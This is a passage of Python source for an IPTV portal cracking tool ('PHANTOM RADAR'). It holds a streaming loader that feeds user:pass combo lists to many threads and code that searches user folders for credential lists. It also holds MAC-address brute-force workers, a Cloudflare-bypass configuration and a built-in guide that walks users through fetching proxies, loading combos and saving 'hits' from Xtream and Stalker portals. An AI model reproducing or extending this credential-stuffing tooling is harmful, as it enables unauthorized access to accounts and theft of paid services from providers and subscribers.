                s['errors'] += 1
    except Exception:
        pass


def _stats_get_all():
    try:
        with _PORTAL_STATS_LOCK:
            return {k: dict(v) for k, v in _PORTAL_STATS.items()}
    except Exception:
        return {}


# ═══ STREAMING COMBO LOADER — 5M+ combos without RAM explosion ═══
_STREAM_QUEUE = _queue.Queue(maxsize=32)
_STREAM_DONE = _threading.Event()


def _safe_stream_put(batch):
    """Non-blocking-safe put. Respects STOP_FLAG. Never hangs."""
    while not STOP_FLAG.is_set() and not EXIT_FLAG.is_set():
        try:
            _STREAM_QUEUE.put(batch, timeout=0.5)
            return True
        except _queue.Full:
            continue
        except Exception:
            return False
    return False


def _count_combo_lines(paths):
    total = 0
    for p in paths:
        try:
            with open(p, 'rb') as f:
                for line in f:
                    s = line.strip()
                    if s and b':' in s and not s.startswith(b'#'):
                        total += 1
        except Exception:
            pass
    return total


def _stream_dispatcher(paths, chunk_size, skip=0):
    skipped = 0
    try:
        for p in paths:
            if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                break
            try:
                batch = []
                with open(p, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                            break
                        line = line.strip()
                        if not line or line.startswith('#') or ':' not in line:
                            continue
                        if skipped < skip:
                            skipped += 1
                            continue
                        batch.append(line)
                        if len(batch) >= chunk_size:
                            if not _safe_stream_put(batch):
                                break
                            batch = []
                if batch and not STOP_FLAG.is_set():
                    _safe_stream_put(batch)
            except Exception as e:
                try:
                    log_scan_error(p, 'STREAM', str(e))
                except Exception:
                    pass
    finally:
        _STREAM_DONE.set()
        try:
            n = int(STATE.get('threads', 64))
            for _ in range(n):
                try:
                    _STREAM_QUEUE.put(None, timeout=0.5)
                except Exception:
                    break
        except Exception:
            pass


def _stream_worker(tid):
    portal = STATE.get('portal') or ''
    if not portal:
        return
    while not STOP_FLAG.is_set() and not EXIT_FLAG.is_set():
        try:
            chunk = _STREAM_QUEUE.get(timeout=2.0)
        except _queue.Empty:
            if _STREAM_DONE.is_set() and _STREAM_QUEUE.empty():
                return
            continue
        if chunk is None:
            return
        try:
            _worker_run(chunk, tid)
        except Exception as e:
            try:
                log_scan_error(portal, 'STREAM-W', str(e))
            except Exception:
                pass


# ═══ CROSS-RUN HIT DEDUPLICATION ═══
def _hit_set_path():
    try:
        return _C.path.join(hits_dir(), 'seen_hits.jsonl')
    except Exception:
        return 'seen_hits.jsonl'


_HIT_SET_LOADED = [False]
_HIT_SET_SAVE_LOCK = _threading.Lock()
_HIT_SET_DIRTY = [0]


def _dedup_load():
    try:
        p = _hit_set_path()
        if not _C.path.isfile(p):
            _HIT_SET_LOADED[0] = True
            return 0
        n = 0
        with open(p, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                s = line.strip()
                if not s:
                    continue
                with HIT_LOCK:
                    HIT_SET.add(s)
                n += 1
                if n > 500000:
                    break
        _HIT_SET_LOADED[0] = True
        return n
    except Exception:
        _HIT_SET_LOADED[0] = True
        return 0


def _dedup_append(key):
    try:
        with _HIT_SET_SAVE_LOCK:
            _HIT_SET_DIRTY[0] += 1
            if _HIT_SET_DIRTY[0] % 50 != 0:
                return
        with open(_hit_set_path(), 'a', encoding='utf-8', errors='ignore') as f:
            f.write(str(key) + '\n')
    except Exception:
        pass


def _combo_roots():
    env = detect_env()
    roots = []

    def add(p):
        if not p:
            return
        try:
            if _C.path.isdir(p):
                ap = _C.path.abspath(p)
                if ap not in roots:
                    roots.append(ap)
        except Exception:
            pass
    try:
        home = _C.environ.get('HOME') or _C.path.expanduser('~') or ''
    except Exception:
        home = ''
    add(_C.getcwd())
    if env == 'termux':
        for sub in ('storage/shared', 'storage/downloads',
                    'storage/documents'):
            add(_C.path.join(home, sub))
        for p in ('/sdcard', '/storage/emulated/0', '/sdcard/Download', '/sdcard/Downloads',
                  '/sdcard/Documents', '/storage/emulated/0/Download', '/storage/emulated/0/Downloads',
                  '/storage/emulated/0/Documents'):
            add(p)
        add(home)
    elif env in ('qpython', 'pydroid'):
        for p in ('/sdcard/qpython', '/sdcard/qpython/scripts3', '/sdcard', '/sdcard/Download',
                  '/sdcard/Downloads', '/sdcard/Documents', '/storage/emulated/0',
                  '/storage/emulated/0/Download', '/storage/emulated/0/Documents'):
            add(p)
        add(home)
    elif env == 'android':
        for p in ('/sdcard', '/sdcard/Download', '/sdcard/Downloads', '/sdcard/Documents',
                  '/storage/emulated/0', '/storage/emulated/0/Download',
                  '/storage/emulated/0/Downloads', '/storage/emulated/0/Documents'):
            add(p)
        add(home)
    elif env == 'windows':
        up = _C.environ.get('USERPROFILE') or home
        for sub in ('Downloads', 'Documents', 'Desktop', 'OneDrive',
                    'OneDrive\\Desktop', 'OneDrive\\Documents'):
            add(_C.path.join(up, sub))
        pub = _C.environ.get('PUBLIC') or 'C:\\Users\\Public'
        add(_C.path.join(pub, 'Downloads'))
        add(_C.path.join(pub, 'Documents'))
        add(home)
    else:
        for sub in ('Downloads', 'Documents', 'Desktop', 'tmp'):
            add(_C.path.join(home, sub))
        add(home)
        add('/tmp')
        add('/var/tmp')
    return roots


def _combo_file_score(path):
    try:
        sz = _C.path.getsize(path)
        if sz < 50 or sz > 200 * 1024 * 1024:
            return 0
        with open(path, 'rb') as f:
            head = f.read(65536)
    except Exception:
        return 0
    if not head or b'\x00' in head:
        return 0
    try:
        text = head.decode('utf-8', errors='ignore')
    except Exception:
        try:
            text = head.decode('latin-1', errors='ignore')
        except Exception:
            return 0
    good = 0
    bad = 0
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if ':' in line and '://' not in line and len(line) < 200:
            u, _, p = line.partition(':')
            u = u.strip()
            p = p.strip()
            if u and p and ' ' not in u and len(u) < 64 and len(p) < 128:
                good += 1
                continue
        bad += 1
        if good + bad >= 300:
            break
    tot = good + bad
    if tot < 5:
        return 0
    return good if (good >= 5 and good / tot >= 0.70) else 0


def _find_combo_folders(max_depth=3, time_budget=8.0):
    roots = _combo_roots()
    found = []
    seen = set()
    t0 = _time.time()
    for r in roots:
        if _time.time() - t0 > time_budget:
            break
        q = [(r, 0)]
        while q:
            if _time.time() - t0 > time_budget:
                break
            d, depth = q.pop(0)
            if depth > max_depth:
                continue
            try:
                with _C.scandir(d) as it:
                    entries = list(it)
            except Exception:
                continue
            for e in entries:
                try:
                    if not e.is_dir(follow_symlinks=False):
                        continue
                    nm = e.name
                    if not nm or nm.startswith('.'):
                        continue
                    if nm.lower() in _COMBO_FOLDER_NAMES:
                        ap = _C.path.abspath(e.path)
                        if ap not in seen:
                            seen.add(ap)
                            found.append(ap)
                    if nm in _SKIP_DIRS:
                        continue
                    if depth < max_depth:
                        q.append((e.path, depth + 1))
                except Exception:
                    continue
    return found


def find_combo_files():
    folders = _find_combo_folders()
    results = []
    seen = set()
    for folder in folders:
        try:
            with _C.scandir(folder) as it:
                entries = list(it)
        except Exception:
            continue
        for e in entries:
            try:
                if not e.is_file(follow_symlinks=False):
                    continue
                fp = e.path
                ap = _C.path.abspath(fp)
                if ap in seen:
                    continue
                seen.add(ap)
                score = _combo_file_score(fp)
                if score > 0:
                    try:
                        sz = _C.path.getsize(fp)
                    except Exception:
                        sz = 0
                    results.append((ap, sz, score))
            except Exception:
                continue
    results.sort(key=lambda x: (-x[2], -x[1]))
    return results, folders

# ═══════════════════════════════════════════════════════════════════
#  CLIPBOARD SUPPORT
# ═══════════════════════════════════════════════════════════════════


def _add_clipboard_support(widget):
    if widget is None:
        return widget

    def _is_text(w):
        try:
            return isinstance(w, _tk.Text)
        except Exception:
            return False

    def _copy(e=None):
        try:
            if _is_text(widget):
                try:
                    sel = widget.get("sel.first", "sel.last")
                except Exception:
                    sel = ""
                if sel:
                    widget.clipboard_clear()
                    widget.clipboard_append(sel)
            else:
                sel = widget.selection_get()
                if sel:
                    widget.clipboard_clear()
                    widget.clipboard_append(sel)
        except Exception:
            pass
        return "break"

    def _paste(e=None):
        try:
            txt = widget.clipboard_get()
            if _is_text(widget):
                try:
                    if widget.tag_ranges("sel"):
                        widget.delete("sel.first", "sel.last")
                except Exception:
                    pass
                widget.insert("insert", txt)
            else:
                try:
                    if widget.selection_present():
                        widget.delete("sel.first", "sel.last")
                except Exception:
                    pass
                widget.insert("insert", txt)
        except Exception:
            pass
        return "break"

    def _cut(e=None):
        try:
            if _is_text(widget):
                try:
                    sel = widget.get("sel.first", "sel.last")
                except Exception:
                    sel = ""
                if sel:
                    widget.clipboard_clear()
                    widget.clipboard_append(sel)
                    widget.delete("sel.first", "sel.last")
            else:
                sel = widget.selection_get()
                if sel:
                    widget.clipboard_clear()
                    widget.clipboard_append(sel)
                    widget.delete("sel.first", "sel.last")
        except Exception:
            pass
        return "break"

    def _sel_all(e=None):
        try:
            if _is_text(widget):
                widget.tag_add("sel", "1.0", "end-1c")
                widget.mark_set("insert", "end-1c")
            else:
                widget.select_range(0, "end")
                widget.icursor("end")
        except Exception:
            pass
        return "break"
    widget.bind("<Control-c>", _copy)
    widget.bind("<Control-C>", _copy)
    widget.bind("<Control-v>", _paste)
    widget.bind("<Control-V>", _paste)
    widget.bind("<Control-x>", _cut)
    widget.bind("<Control-X>", _cut)
    widget.bind("<Control-a>", _sel_all)
    widget.bind("<Control-A>", _sel_all)
    widget.bind("<Control-Insert>", _copy)
    widget.bind("<Shift-Insert>", _paste)
    widget.bind("<Shift-Delete>", _cut)

    def _menu(e):
        try:
            m = _tk.Menu(widget, tearoff=0, bg="#0a1810", fg="#6dffb0",
                         activebackground="#00ff41", activeforeground="#000000",
                         bd=1, relief="solid")
            m.add_command(label="Cut", command=_cut, accelerator="Ctrl+X")
            m.add_command(label="Copy", command=_copy, accelerator="Ctrl+C")
            m.add_command(label="Paste", command=_paste, accelerator="Ctrl+V")
            m.add_separator()
            m.add_command(
                label="Select All",
                command=_sel_all,
                accelerator="Ctrl+A")
            m.tk_popup(e.x_root, e.y_root)
        except Exception:
            pass
    widget.bind("<Button-3>", _menu)
    return widget

# ═══ LIVE CONTROL HELPERS ═══


def set_threads_live(n):
    try:
        n = max(1, min(512, int(n)))
        with STATE_LOCK:
            STATE['threads'] = n
        return True
    except Exception:
        return False


def set_delay_live(ms):
    try:
        ms = max(0, int(ms))
        with STATE_LOCK:
            STATE['delay_ms'] = ms
        return True
    except Exception:
        return False


def set_hit_limit_live(n):
    try:
        n = max(0, int(n))
        with STATE_LOCK:
            STATE['hit_limit'] = n
        return True
    except Exception:
        return False


def add_mac_workers_live(extra=64):
    try:
        extra = max(1, min(128, int(extra)))
        global MAC_WORKER_THREADS
        for _ in range(extra):
            try:
                t = _threading.Thread(target=_mac_worker_loop,
                                      args=(len(MAC_WORKER_THREADS),),
                                      daemon=True, name=f"mac-live-{len(MAC_WORKER_THREADS)}")
                t.start()
                MAC_WORKER_THREADS.append(t)
            except Exception:
                break
        return len(MAC_WORKER_THREADS)
    except Exception:
        return len(MAC_WORKER_THREADS)

# ═══ PLACEHOLDER FUNCTIONS used by CLI paths ═══


def start_key_listener():
    pass


def show_dns(dns):
    if not dns:
        return
    safe_print(f"\n{ICE}─── DNS INTEL ───{RST}")
    safe_print(f"  Hostname : {dns.get('hostname', '-')}")
    safe_print(f"  IP       : {dns.get('ip', '-')}")
    safe_print(f"  Status   : {dns.get('status', '-')}")
    safe_print(
        f"  HTTP     : {dns.get('status_code', '-')}  Server: {dns.get('server_hdr', '-')}")
    safe_print(
        f"  Country  : {dns.get('country', '-')} ({dns.get('country_code', '')})")
    safe_print(
        f"  City     : {dns.get('city', '-')}  TZ: {dns.get('timezone', '-')}")
    safe_print(f"  ISP      : {dns.get('isp', '-')}")
    safe_print(f"  Cloudflare: {'YES' if dns.get('cloudflare') else 'NO'}")


def _do_m3u_checker():
    safe_print(
        f"{GOLD}M3U CHECKER not available in this build's CLI quick-path.{RST}")


def _port_scan_menu():
    safe_print(
        f"{GOLD}Port scan menu not available in this build's CLI quick-path.{RST}")


def _do_settings_menu():
    safe_print(
        f"{GOLD}Settings menu not available in this build's CLI quick-path.{RST}")


def _mac_pick_path_menu():
    safe_print(f"{ICE}MAC path selection — using AUTO-TRY ALL PATHS{RST}")
    return None


def _mac_load_slot(slot):
    safe_print(
        f"{ MAC_SLOT_COLORS.get( slot, WHT)}  (use GUI to load MAC file for { MAC_SLOT_LABELS.get( slot, '?')}){RST}")


def _choose_combo_source():
    safe_print(
        f"{ICE}Combo source — use GUI to select, or place in combo/ folder{RST}")
    return []


# ═══════════════════════════════════════════════════════════════════
#  THEME SYSTEM — live swappable colour palettes
# ═══════════════════════════════════════════════════════════════════
THEMES = {
    'Nightfall': {
        'FONT_FAMILY': 'Consolas', 'BTN_RELIEF': 'flat', 'BTN_BORDER': 0,
        'C_BG': '#05050f', 'C_BG2': '#0a0a1a', 'C_PANEL': '#0d0d20', 'C_PANEL_HDR': '#141428',
        'C_EDGE': '#2a2a4a', 'C_EDGE_HI': '#00f0ff', 'C_EDGE_DIM': '#1a1a3a',
        'C_TEXT': '#e8e8f0', 'C_TEXT2': '#00f0ff', 'C_DIM': '#5f5f7a', 'C_HDR': '#00f0ff', 'C_YELLOW': '#ffdd00', 'C_GOLD': '#ffcc00', 'C_RED': '#ff2050', 'C_GRN': '#00ff88',
        'C_BLU': '#00aaff', 'C_MAG': '#ff00ff', 'C_ORG': '#ff8c00', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#00f0ff', 'C_BLACK': '#000000',
        'RADAR_BG': '#05050f', 'RADAR_GRID': '#1a1a3a', 'RADAR_RING': '#00f0ff', 'RADAR_RING2': '#2a2a4a', 'RADAR_SWEEP': '#00f0ff', 'RADAR_SWEEP2': '#ffffff', 'BANNER_BG': '#0a0a1a', 'TICKER_BG': '#05050f', 'SOUND': 'hit_fast.wav',
    },

    'Purple': {
        'FONT_FAMILY': 'Consolas', 'BTN_RELIEF': 'groove', 'BTN_BORDER': 1,
        'C_BG': '#0a001a', 'C_BG2': '#120026', 'C_PANEL': '#1a0033', 'C_PANEL_HDR': '#15002a',
        'C_EDGE': '#2d004d', 'C_EDGE_HI': '#d500ff', 'C_EDGE_DIM': '#200040',
        'C_TEXT': '#e0b0ff', 'C_TEXT2': '#b088ff', 'C_DIM': '#8866aa', 'C_HDR': '#ff66ff', 'C_YELLOW': '#ffcc00', 'C_GOLD': '#ffd700', 'C_RED': '#ff2244', 'C_GRN': '#00ff88',
        'C_BLU': '#3b82f6', 'C_MAG': '#d500ff', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#00ffff', 'C_BLACK': '#000000',
        'RADAR_BG': '#0a001a', 'RADAR_GRID': '#200040', 'RADAR_RING': '#3d0066',
        'RADAR_RING2': '#2a004d', 'RADAR_SWEEP': '#5c00a3', 'RADAR_SWEEP2': '#d500ff', 'BANNER_BG': '#120026', 'TICKER_BG': '#0a001a', 'SOUND': 'hit_fast.wav',
    },
    'Green': {
        'FONT_FAMILY': 'Courier New', 'BTN_RELIEF': 'ridge', 'BTN_BORDER': 2,
        'C_BG': '#050a05', 'C_BG2': '#0a120a', 'C_PANEL': '#0a1810', 'C_PANEL_HDR': '#061a0d',
        'C_EDGE': '#0f3a1f', 'C_EDGE_HI': '#00ff41', 'C_EDGE_DIM': '#0a2614',
        'C_TEXT': '#6dffb0', 'C_TEXT2': '#00ff7f', 'C_DIM': '#4d8a5f', 'C_HDR': '#00ff88',
        'C_YELLOW': '#ffcc00', 'C_GOLD': '#f5c518', 'C_RED': '#ff2a2a', 'C_GRN': '#00ff41',
        'C_BLU': '#3b82f6', 'C_MAG': '#d946ef', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#22d3ee', 'C_BLACK': '#000000',
        'RADAR_BG': '#000a02', 'RADAR_GRID': '#0a2a10', 'RADAR_RING': '#0f5a20',
        'RADAR_RING2': '#0d3a17', 'RADAR_SWEEP': '#1a6a25', 'RADAR_SWEEP2': '#5aff80',
        'BANNER_BG': '#021a08', 'TICKER_BG': '#000a02',
        'SOUND': 'hit_fast.wav',
    },
    'Blue': {
        'FONT_FAMILY': 'Segoe UI', 'BTN_RELIEF': 'flat', 'BTN_BORDER': 0,
        'C_BG': '#040816', 'C_BG2': '#0a1020', 'C_PANEL': '#0a1830', 'C_PANEL_HDR': '#061228',
        'C_EDGE': '#0f2050', 'C_EDGE_HI': '#00aaff', 'C_EDGE_DIM': '#0a1a38',
        'C_TEXT': '#a0d4ff', 'C_TEXT2': '#4aa8ff', 'C_DIM': '#5f7fa0', 'C_HDR': '#3bbcff', 'C_YELLOW': '#ffdd44', 'C_GOLD': '#ffc107', 'C_RED': '#ff4d6d', 'C_GRN': '#4ade80',
        'C_BLU': '#3b82f6', 'C_MAG': '#a855f7', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#22d3ee', 'C_BLACK': '#000000',
        'RADAR_BG': '#020a20', 'RADAR_GRID': '#0a2050', 'RADAR_RING': '#0f4080',
        'RADAR_RING2': '#0d2a60', 'RADAR_SWEEP': '#1a4a90', 'RADAR_SWEEP2': '#5ac8ff', 'BANNER_BG': '#021232', 'TICKER_BG': '#020820',
        'SOUND': 'hit_beep.wav',
    },
    'Teal': {
        'FONT_FAMILY': 'Consolas', 'BTN_RELIEF': 'solid', 'BTN_BORDER': 1,
        'C_BG': '#041212', 'C_BG2': '#082020', 'C_PANEL': '#0a2828', 'C_PANEL_HDR': '#062020',
        'C_EDGE': '#0f4040', 'C_EDGE_HI': '#00ddc8', 'C_EDGE_DIM': '#0a2a2a',
        'C_TEXT': '#8ff5e8', 'C_TEXT2': '#20d0b8', 'C_DIM': '#4d8a82', 'C_HDR': '#4ee5cc',
        'C_YELLOW': '#f5d547', 'C_GOLD': '#f0c020', 'C_RED': '#ff5555', 'C_GRN': '#4ade80',
        'C_BLU': '#3b82f6', 'C_MAG': '#e879f9', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#22d3ee', 'C_BLACK': '#000000',
        'RADAR_BG': '#021010', 'RADAR_GRID': '#0a3030', 'RADAR_RING': '#0f5555',
        'RADAR_RING2': '#0a3a3a', 'RADAR_SWEEP': '#1a6666', 'RADAR_SWEEP2': '#5af5dd',
        'BANNER_BG': '#022020', 'TICKER_BG': '#021010',
        'SOUND': 'hit_fast.wav',
    },
    'Pink': {
        'FONT_FAMILY': 'Segoe UI', 'BTN_RELIEF': 'groove', 'BTN_BORDER': 1,
        'C_BG': '#14040c', 'C_BG2': '#200814', 'C_PANEL': '#2a0a1a', 'C_PANEL_HDR': '#200610',
        'C_EDGE': '#501030', 'C_EDGE_HI': '#ff44cc', 'C_EDGE_DIM': '#2a0a20',
        'C_TEXT': '#ffb0e0', 'C_TEXT2': '#ff66cc', 'C_DIM': '#a05a80', 'C_HDR': '#ff88dd',
        'C_YELLOW': '#ffdd44', 'C_GOLD': '#ffc107', 'C_RED': '#ff3060', 'C_GRN': '#4ade80',
        'C_BLU': '#3b82f6', 'C_MAG': '#ff44cc', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#22d3ee', 'C_BLACK': '#000000',
        'RADAR_BG': '#180418', 'RADAR_GRID': '#501040', 'RADAR_RING': '#802060',
        'RADAR_RING2': '#3a0a30', 'RADAR_SWEEP': '#a0207a', 'RADAR_SWEEP2': '#ff88dd',
        'BANNER_BG': '#20061c', 'TICKER_BG': '#14040c',
        'SOUND': 'hit_beep.wav',
    },
    'Red': {
        'FONT_FAMILY': 'Consolas', 'BTN_RELIEF': 'ridge', 'BTN_BORDER': 2,
        'C_BG': '#140404', 'C_BG2': '#200808', 'C_PANEL': '#2a0a0a', 'C_PANEL_HDR': '#200606',
        'C_EDGE': '#501010', 'C_EDGE_HI': '#ff2222', 'C_EDGE_DIM': '#2a0808',
        'C_TEXT': '#ffb0b0', 'C_TEXT2': '#ff5555', 'C_DIM': '#a05050', 'C_HDR': '#ff6666',
        'C_YELLOW': '#ffdd44', 'C_GOLD': '#ffc107', 'C_RED': '#ff2222', 'C_GRN': '#4ade80',
        'C_BLU': '#3b82f6', 'C_MAG': '#e879f9', 'C_ORG': '#fb923c', 'C_LIM': '#84cc16',
        'C_SKY': '#38bdf8', 'C_CYAN': '#22d3ee', 'C_BLACK': '#000000',
        'RADAR_BG': '#180404', 'RADAR_GRID': '#501010', 'RADAR_RING': '#802020',
        'RADAR_RING2': '#3a0808', 'RADAR_SWEEP': '#a02020', 'RADAR_SWEEP2': '#ff8888',
        'BANNER_BG': '#200606', 'TICKER_BG': '#140404',
        'SOUND': 'abort_beep.wav',
    },
    'Grey': {
        'FONT_FAMILY': 'Segoe UI', 'BTN_RELIEF': 'flat', 'BTN_BORDER': 1,
        'C_BG': '#101010', 'C_BG2': '#181818', 'C_PANEL': '#202020', 'C_PANEL_HDR': '#181818',
        'C_EDGE': '#303030', 'C_EDGE_HI': '#b0b0b0', 'C_EDGE_DIM': '#202020',
        'C_TEXT': '#d0d0d0', 'C_TEXT2': '#a0a0a0', 'C_DIM': '#707070', 'C_HDR': '#e0e0e0',
        'C_YELLOW': '#e0c040', 'C_GOLD': '#d4a020', 'C_RED': '#e05050', 'C_GRN': '#80c080',
        'C_BLU': '#6090e0', 'C_MAG': '#c070d0', 'C_ORG': '#d09050', 'C_LIM': '#90b050',
        'C_SKY': '#80c0e0', 'C_CYAN': '#80d0d0', 'C_BLACK': '#000000',
        'RADAR_BG': '#0a0a0a', 'RADAR_GRID': '#252525', 'RADAR_RING': '#404040',
        'RADAR_RING2': '#303030', 'RADAR_SWEEP': '#505050', 'RADAR_SWEEP2': '#c0c0c0',
        'BANNER_BG': '#151515', 'TICKER_BG': '#0a0a0a',
        'SOUND': 'radar_beep.wav',
    },
}
_THEME_FILE = None


def _theme_file():
    global _THEME_FILE
    if _THEME_FILE is None:
        try:
            _THEME_FILE = _C.path.join(base_dir(), 'theme.json')
        except Exception:
            _THEME_FILE = 'theme.json'
    return _THEME_FILE


# ═══════════════════════════════════════════════════════════════════
#  NODRIVER CF BYPASS CONFIG  (referenced by _h_nodriver dialog)
# ═══════════════════════════════════════════════════════════════════
NODRIVER_CONFIG = {
    'enabled': False,
    'headless': True,
    'url': '',
    'installed': False,
}
_NODRIVER_CONFIG_FILE = [None]


def _nodriver_config_path():
    try:
        if _NODRIVER_CONFIG_FILE[0] is None:
            _NODRIVER_CONFIG_FILE[0] = _C.path.join(base_dir(), 'nodriver_config.json')
        return _NODRIVER_CONFIG_FILE[0]
    except Exception:
        return 'nodriver_config.json'


def _nodriver_save():
    try:
        with open(_nodriver_config_path(), 'w', encoding='utf-8') as f:
            _json.dump(NODRIVER_CONFIG, f, indent=2)
    except Exception:
        pass


def _nodriver_load():
    try:
        p = _nodriver_config_path()
        if _C.path.isfile(p):
            with open(p, 'r', encoding='utf-8') as f:
                data = _json.load(f)
            if isinstance(data, dict):
                for k in ('enabled', 'headless', 'url'):
                    if k in data:
                        NODRIVER_CONFIG[k] = data[k]
    except Exception:
        pass
    try:
        import importlib
        importlib.import_module('nodriver')
        NODRIVER_CONFIG['installed'] = True
    except ImportError:
        try:
            importlib.import_module('uc')
            NODRIVER_CONFIG['installed'] = True
        except ImportError:
            NODRIVER_CONFIG['installed'] = False


try:
    _nodriver_load()
except Exception:
    pass


def load_saved_theme():
    try:
        p = _theme_file()
        if _C.path.isfile(p):
            with open(p, 'r', encoding='utf-8') as f:
                d = _json.load(f)
            name = d.get('theme', 'Nightfall')
            if name in THEMES:
                with STATE_LOCK:
                    STATE['theme'] = name
                return name
    except Exception:
        pass
    return 'Nightfall'


def save_theme(name):
    try:
        with open(_theme_file(), 'w', encoding='utf-8') as f:
            _json.dump({'theme': name}, f)
    except Exception:
        pass


def _theme_colour_map(old_theme, new_theme):
    old = THEMES.get(old_theme, THEMES['Nightfall'])
    new = THEMES.get(new_theme, THEMES['Nightfall'])
    m = {}
    for k in old:
        if k in ('SOUND', 'FONT_FAMILY', 'BTN_RELIEF', 'BTN_BORDER'):
            continue
        o = old[k]
        n = new.get(k, o)
        if o and n and o.lower() != n.lower():
            m[o.lower()] = n
    return m


def apply_theme_live(root, old_name, new_name):
    try:
        cmap = _theme_colour_map(old_name, new_name)
        new_theme = THEMES.get(new_name, THEMES['Nightfall'])
        new_font = new_theme.get('FONT_FAMILY', 'Consolas')
        new_relief = new_theme.get('BTN_RELIEF', 'flat')
        new_bd = new_theme.get('BTN_BORDER', 0)
    except Exception:
        return
    
    keys = ('bg', 'fg', 'activebackground', 'activeforeground',
            'highlightbackground', 'highlightcolor', 'selectcolor', 'insertbackground')

    def _walk(w):
        try:
            if cmap:
                for k in keys:
                    try:
                        cur = w.cget(k)
                        if isinstance(cur, str) and cur.lower() in cmap:
                            w.configure(**{k: cmap[cur.lower()]})
                    except Exception:
                        pass
            
            # Fonts
            try:
                cur_font = w.cget('font')
                if cur_font:
                    if isinstance(cur_font, tuple):
                        if len(cur_font) >= 1 and cur_font[0] != new_font:
                            w.configure(font=(new_font,) + cur_font[1:])
                    elif isinstance(cur_font, str):
                        parts = cur_font.split()
                        if parts and parts[0] != new_font:
                            parts[0] = new_font
                            w.configure(font=tuple(parts))
            except Exception:
                pass

            # Buttons
            if isinstance(w, _tk.Button):
                try:
                    w.configure(relief=new_relief, bd=new_bd)
                except Exception:
                    pass

            for child in w.winfo_children():
                _walk(child)
        except Exception:
            pass
    try:
        _walk(root)
    except Exception:
        pass

# ═══════════════════════════════════════════════════════════════════
#  QUICKSTART WIZARD
# ═══════════════════════════════════════════════════════════════════


def show_wizard(parent, colors, fonts, mk_btn):
    (C_BG, C_BG2, C_PANEL, C_EDGE_HI, C_TEXT2, C_HDR, C_GOLD,
     C_YELLOW, C_RED, C_GRN, C_CYAN, C_MAG, C_LIM, C_ORG, C_BLACK) = colors
    (F9, F9B, F10B, F12B, F14B) = fonts

    win = _tk.Toplevel(parent)
    win.title("📡 PHANTOM RADAR — COMPLETE USER GUIDE · Bay: Entertainmet")
    win.configure(bg=C_BG)
    win.geometry("920x760")
    try:
        win.transient(parent)
    except Exception:
        pass

    hdr = _tk.Frame(win, bg=C_BG2)
    hdr.pack(fill="x")
    _tk.Label(hdr, text="  🌌  COMPLETE USER GUIDE  ", fg=C_HDR, bg=C_BG2,
              font=F14B).pack(side="left", padx=8, pady=8)
    _tk.Label(hdr, text=f"  {AUTHOR_LINE}  ", fg=C_GOLD, bg=C_BG2,
              font=F9B).pack(side="right", padx=8, pady=8)

    body = _tk.Frame(win, bg=C_BG)
    body.pack(fill="both", expand=True, padx=8, pady=6)

    pages = [
        ("🎯 QUICK START — FIRST SCAN IN 5 MINUTES", C_CYAN, [
            "STEP 1  Launch: double-click NIGHTFALL_SHADOW_HUNT.py",
            "        or: python NIGHTFALL_SHADOW_HUNT.py --cli  (terminal mode)",
            "",
            "STEP 2  LEFT panel → TARGETS → type portal hostname",
            "        M3U-A: iptv.example.com   (for Xtream/M3U)",
            "        MAC:   mag.example.com:8080   (for Stalker)",
            "",
            "STEP 3  Click ⚡ DNS on that row",
            "        Wait for: ✓ ONLINE · 1.2.3.4 · Country",
            "",
            "STEP 4  PROXY MANAGER → ⬇ FETCH & VALIDATE",
            "        Downloads 35+ GitHub sources, validates 3s each",
            "        Takes 60-90s. Result: 'N loaded' in panel",
            "",
            "STEP 5  Load combos:",
            "        M3U:  📂 ALPHA STRIKE → pick .txt (user:pass per line)",
            "        MAC:  Mode=random, Target=50K, load MAC combos OR",
            "              let auto-generation handle it (no file needed)",
            "",
            "STEP 6  Check MODE radio (center panel bottom):",
            "        M3U · MAC · BOTH   ← select which scan to run",
            "",
            "STEP 7  ⚙ SCAN SETTINGS → Threads=32, Delay=0, Hit Limit=0",
            "",
            "STEP 8  Press ▶ FIRE. Radar sweeps. Live feed updates.",
            "",
            "STEP 9  Files auto-save:",
            "        M3U → …/ALPHA_TEAM_BATTALION/hits/",
            "        MAC → …/ALPHA_TEAM_BATTALION/Mac Hits/",
        ]),

        ("🪪 SCANNER IDENTITY · LANGUAGE", C_MAG, [
            "PURPOSE: Tag every hit file with your name + pick UI language",
            "",
            "NAME FIELD",
            "  • Type any name/tag (max 40 chars)",
            "  • 💾 saves it — appears in every hit header",
            "  • Default: 👑 ❖ 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 ❖ 👑",
            "",
            "LANGUAGE DROPDOWN",
            "  • 6 languages: EN · DE · ES · AR · TR · FR",
            "  • Switches LIVE — no restart needed",
            "  • All panel headers, buttons update instantly",
            "  • Choice saved between launches",
        ]),

        ("🎯 TARGETS · DNS · SIDE HUNT", C_CYAN, [
            "PURPOSE: Point the scanner at a server, verify it's alive",
            "",
            "TARGET ROWS",
            "  • M3U-A — primary Xtream/M3U portal",
            "  • M3U-B — secondary (parallel scan, different host)",
            "  • MAC   — Stalker / MAG portal",
            "  • Port is optional: host:8080 → uses port 8080",
            "  • Both accept full URLs (http://...) — auto-cleaned",
            "",
            "⚡ DNS BUTTON (per row)",
            "  • Resolves IP, does TCP/HTTP probes, geo lookup",
            "  • Shows: status · IP · country · Cloudflare detection",
            "  • CF flag updates header badge (☁ CF:YES/NO)",
            "",
            "🎯 HUNT BUTTON (per row)",
            "  • Finds sibling hosts on same IP (PTR records + DNS)",
            "  • Probes common prefixes: www, cdn, api, panel, portal...",
            "  • Logs results (ON/OFF · hostname · IP) to live feed",
            "  • Useful for finding alternate portals on same server",
            "",
            "TIP: If DNS shows OFFLINE but browser loads it,",
            "     the server may block Python clients — try CloudScraper.",
